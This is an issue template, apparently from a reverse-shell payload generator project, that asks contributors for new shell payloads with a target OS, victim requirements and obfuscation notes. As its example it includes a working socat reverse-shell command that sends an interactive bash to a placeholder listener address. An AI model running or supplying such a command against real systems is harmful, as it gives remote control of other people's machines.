---
name: "Payload Request"
about: "Request a new shell type or payload template"
title: "[PAYLOAD] <short description, e.g. 'Add socat PTY reverse shell'>"
labels: ["payload-request", "enhancement"]
assignees: []
---

## Payload Details

**Suggested name** (lowercase, underscores):
`my_payload_name`

**Target OS:**
- [ ] Linux
- [ ] Windows
- [ ] Any / Cross-platform

**Category:**
- [ ] terminal
- [ ] web
- [ ] staged
- [ ] other: ___________

**Short description** (one sentence for the `list` output):
> e.g. "Socat-based reverse shell with PTY support — better interactivity than bash/tcp."

---

## Shell Command / Template

Paste the raw shell command. Replace your IP/port with `{{LIP}}` and `{{LPORT}}`.
If the payload uses variable names (e.g. `$client`), mark them as `{{VAR_SOMETHING}}`.

```bash
# Example:
socat TCP:{{LIP}}:{{LPORT}} EXEC:'bash -li',pty,stderr,setsid,sigint,sane
```

---

## Why This Payload?

Explain the scenario where this shell is useful and what makes it different from existing payloads.

> e.g. "socat provides a fully interactive PTY out of the box without needing the stty dance.
> Useful on CTF boxes where socat is pre-installed."

---

## Requirements on the Victim

List any binaries or libraries the victim needs for the payload to work.

- [ ] None (pure shell builtins)
- [ ] `python3`
- [ ] `socat`
- [ ] `perl`
- [ ] `ruby`
- [ ] other: ___________

---

## Can You Implement It?

- [ ] Yes, I'll submit a PR (please review [CONTRIBUTING.md](../../CONTRIBUTING.md) first)
- [ ] No, requesting someone else to implement

---

## Additional Context

Any edge cases, encoding requirements, or obfuscation notes worth knowing?
